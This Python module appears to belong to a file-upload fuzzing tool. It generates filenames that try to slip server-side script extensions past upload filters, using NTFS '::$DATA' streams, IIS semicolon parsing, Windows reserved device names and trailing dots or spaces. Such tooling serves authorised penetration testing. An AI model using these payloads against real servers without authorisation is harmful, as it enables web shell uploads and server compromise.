# -*- coding: utf-8 -*-
"""Windows 特性绕过策略"""

from .base import FuzzStrategy
from ..utils.helpers import extract_filename_parts
from ..utils.constants import BACKEND_LANGUAGES


class WindowsFeaturesStrategy(FuzzStrategy):
    name = "windows_features"
    description = "Windows filesystem bypass techniques"
    category = "windows_features"

    RESERVED_NAMES = ['con', 'aux', 'nul', 'prn', 'com1', 'com2', 'lpt1', 'lpt2']

    def generate(self, template, filename, extension, content_type):
        _, _, filename_match = extract_filename_parts(template)
        if not filename_match:
            return

        base_name = filename.rsplit('.', 1)[0] if '.' in filename else filename

        for lang in self.config.target_languages:
            ext = BACKEND_LANGUAGES[lang][0]

            ads_patterns = [
                '{}.{}::$DATA'.format(base_name, ext),
                '{}.{}::$DATA......'.format(base_name, ext),
                '{}:{}'.format(base_name, ext),
            ]

            for pattern in ads_patterns:
                yield self._replace_filename(template, filename_match, pattern)

            iis_patterns = [
                '{}.{};.jpg'.format(base_name, ext),
                '{}.{};.png'.format(base_name, ext),
                '{}.{};jpg'.format(base_name, ext),
            ]

            for pattern in iis_patterns:
                yield self._replace_filename(template, filename_match, pattern)

            for device in self.RESERVED_NAMES:
                yield self._replace_filename(template, filename_match,
                                            '{}.{}'.format(device, ext))

            trailing_patterns = [
                '{}.{}.'.format(base_name, ext),
                '{}.{}..'.format(base_name, ext),
                '{}.{} '.format(base_name, ext),
                '{}.{}. . .'.format(base_name, ext),
            ]

            for pattern in trailing_patterns:
                yield self._replace_filename(template, filename_match, pattern)
